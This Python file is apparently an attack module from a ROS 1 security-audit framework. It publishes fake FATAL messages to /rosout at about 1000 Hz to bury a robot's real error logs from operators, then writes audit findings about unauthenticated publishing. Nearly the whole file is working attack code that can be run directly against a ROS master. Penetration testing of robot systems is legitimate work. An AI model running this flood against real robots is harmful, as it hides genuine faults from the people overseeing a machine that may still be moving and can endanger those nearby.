"""ros1_rosout_flood: publishes FATAL-level rosgraph_msgs/Log messages to /rosout
at a high rate, overwhelming the aggregator and hiding legitimate log messages
in the noise — an observability DoS, not a network DoS. The robot may continue
to operate, but its operator loses visibility into real errors during the flood."""
from __future__ import annotations

import os
import time

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams, install_graceful_sigterm

TARGET_HZ = 1000


class ROS1RosoutFloodModule(AttackModule):
    MODULE_NAME = "ros1_rosout_flood"
    ROS_VERSION = "1"
    PHASE = "post"
    DEFAULT_DURATION = 15
    DESCRIPTION = (
        "Publishes fake FATAL messages to /rosout at a high rate, hiding "
        "the robot's real log messages in the noise."
    )
    REQUIRED_PARAMS: list[str] = []
    OPTIONAL_PARAMS = ["duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.master_uri:
            raise ValueError("Required parameter 'master_uri'")

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rospy
        from rosgraph_msgs.msg import Log

        os.environ["ROS_MASTER_URI"] = params.master_uri

        self.log.info(f"Starting rosout flood against /rosout for {params.duration_seconds}s (~{TARGET_HZ} Hz)")
        self.log.warning("Flooding fake FATAL messages — conceal real logs in any /rosout monitor")

        rospy.init_node("rosario_rosout_flood", anonymous=True, disable_signals=True)
        install_graceful_sigterm("flood cancelled")
        pub = rospy.Publisher("/rosout", Log, queue_size=1000)
        # Allow TCPROS to connect to subscribers (rosout_agg,
        # rqt_console…) before starting to publish.
        time.sleep(0.5)

        msg_count = 0
        max_subs = 0
        start = time.time()
        end_time = start + params.duration_seconds
        rate = rospy.Rate(TARGET_HZ)
        last_pct = -5

        try:
            while time.time() < end_time and not rospy.is_shutdown():
                log_msg = Log()
                log_msg.header.stamp = rospy.Time.now()
                log_msg.level = Log.FATAL
                log_msg.name = "/rosario_rosout_flood"
                log_msg.msg = f"ROSARIO_FLOOD_{msg_count}: fake message to conceal real logs"
                log_msg.file = ""
                log_msg.function = ""
                log_msg.line = 0
                pub.publish(log_msg)
                msg_count += 1
                max_subs = max(max_subs, pub.get_num_connections())

                if msg_count % 500 == 0:
                    elapsed = time.time() - start
                    freq = msg_count / max(elapsed, 0.001)
                    self.log.warning(f"[ROSOUT FLOOD] {msg_count} FATAL falsos @ {freq:.0f} Hz")
                    pct = int(100 * elapsed / max(params.duration_seconds, 1))
                    if pct - last_pct >= 5:
                        self.log.progress(elapsed / params.duration_seconds, f"flood · {msg_count} msgs")
                        last_pct = pct
                rate.sleep()
            self.log.progress(1.0, "finished")
        except Exception as e:
            self.log.warning(f"rosout flood error: {e}")
        finally:
            try:
                rospy.signal_shutdown("rosout flood complete")
            except Exception:
                pass

        elapsed = time.time() - start
        avg_hz = msg_count / max(elapsed, 0.001)

        self.log.success(f"Rosout flood complete: {msg_count} FATAL messages @ {avg_hz:.0f} Hz")

        # HIGH/confirmed only if at least one real /rosout subscriber was present (e.g.
        # rosout_agg, rqt_console) during the flood — without that, no operator's
        # visibility is affected; it only shows that /rosout accepts unauthenticated
        # publishing.
        if max_subs > 0:
            flood_severity = Severity.HIGH
            flood_confidence = "confirmed"
            flood_title = "Rosout flood: real logs hidden among FATAL noise"
            flood_desc = (
                f"Published {msg_count} fake FATAL messages to '/rosout' at {avg_hz:.0f} Hz "
                f"average over {elapsed:.1f}s with {max_subs} connected subscriber(s) "
                f"(rosout_agg, rqt_console or another monitor). Its log view is flooded with "
                f"noise, concealing real robot errors during the attack."
            )
        else:
            flood_severity = Severity.MEDIUM
            flood_confidence = "potential"
            flood_title = "Rosout flood executed (no subscriber observed)"
            flood_desc = (
                f"Published {msg_count} fake FATAL messages to '/rosout' at {avg_hz:.0f} Hz "
                f"average over {elapsed:.1f}s, but no connected subscribers were detected "
                f"to /rosout during the flood: this shows that the topic accepts unauthenticated "
                f"publishing, but does not show that a real operator lost visibility."
            )

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=flood_severity,
            summary=f"Rosout flood: {msg_count} fake FATAL messages on /rosout ({avg_hz:.0f} Hz promedio, "
                    f"{'effect confirmed' if max_subs > 0 else 'no confirmed effect'})",
            findings=[
                Finding(
                    title=flood_title,
                    description=flood_desc,
                    evidence=f"Messages: {msg_count} | Freq: {avg_hz:.0f} Hz | Level: FATAL | Subs: {max_subs}",
                    severity=flood_severity,
                    confidence=flood_confidence,
                ),
                Finding(
                    title="/rosout without authentication or source control",
                    description=(
                        "Any node registered with the master can publish to '/rosout' at the "
                        "any desired severity. ROS 1 does not distinguish legitimate log messages from "
                        "injected by an attacker."
                    ),
                    evidence=f"master_uri={params.master_uri}",
                    severity=Severity.MEDIUM,
                ),
            ],
            success=True,
        )
